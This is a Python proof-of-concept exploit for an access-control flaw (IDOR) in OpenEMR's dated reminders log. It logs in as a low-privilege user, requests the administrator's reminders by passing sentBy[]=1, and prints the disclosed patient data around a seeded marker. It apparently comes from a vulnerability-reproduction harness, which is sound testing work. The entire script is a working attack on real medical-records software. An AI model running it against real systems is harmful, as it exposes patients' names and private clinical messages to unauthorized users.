#!/usr/bin/env python3
"""
CVE-2026-33304 - OpenEMR < 8.0.0.2 Dated Reminders Log IDOR (read/confirm only)

interface/main/dated_reminders/dated_reminders_log.php passes the GET arrays sentBy[] and
sentTo[] straight into logRemindersArray() (dr.dr_from_ID / dated_reminders_link.to_id)
with no check that the requesting user is one of those IDs. Any authenticated user can read
other users' dated reminders, including patient names and free-text message content.

Tested as the LOW-PRIV user. Confirm (read-only): querying sentBy[]=1 (admin) returns the
Stage-0 seeded reminder 'AMNDRREMx7' authored by admin for patient 1001.

Canonical AMENDER interface: --target --user --password --site --probe-file
Exit: 0 confirmed, 2 not confirmed, 3 env/connection error.
"""
import argparse
import os
import sys

sys.path.insert(0, os.path.dirname(os.path.abspath(__file__)))
try:
    from _amender_lib import session_login, get_csrf
    import requests
except ImportError:
    sys.exit(3)

ENDPOINT = "/interface/main/dated_reminders/dated_reminders_log.php"
MARKER = "AMNDRREMx7"


def main():
    ap = argparse.ArgumentParser()
    ap.add_argument("--target", required=True)
    ap.add_argument("--user", default="lowpriv")
    ap.add_argument("--password", default="")
    ap.add_argument("--site", default="default")
    ap.add_argument("--probe-file", dest="probe_file", default="")
    args, _ = ap.parse_known_args()

    base = args.target.rstrip("/")
    sess = session_login(base, args.site, args.user, args.password)
    if sess is None:
        print("[-] Login failed - check credentials/site.")
        return 2
    tok = get_csrf(sess, base, args.site)
    if not tok:
        print("[-] Could not obtain CSRF token.")
        return 2
    try:
        # sentBy[]=1 -> admin's reminders (victim), as the low-priv attacker
        r = sess.get(base + ENDPOINT, params=[("site", args.site),
                                              ("csrf_token_form", tok), ("sentBy[]", "1")],
                     timeout=20, verify=False)
        body = r.text
    except requests.RequestException as e:
        print("[-] Connection error: %s" % e)
        return 3

    if "csrfNotVerified" in body or "login_screen.php" in body:
        print("[-] Session/CSRF rejected - not confirmed.")
        return 2
    if MARKER in body:
        print("[+] CVE-2026-33304 CONFIRMED - cross-user dated-reminder disclosure via sentBy[].")
        print("[+] Low-priv '%s' read admin's reminder + patient data:" % args.user)
        idx = body.find(MARKER)
        print("    ..." + body[max(0, idx - 40):idx + 60].replace("\n", " ") + "...")
        return 0
    print("[-] Not confirmed; marker '%s' absent (seed missing?)." % MARKER)
    return 2


if __name__ == "__main__":
    sys.exit(main())
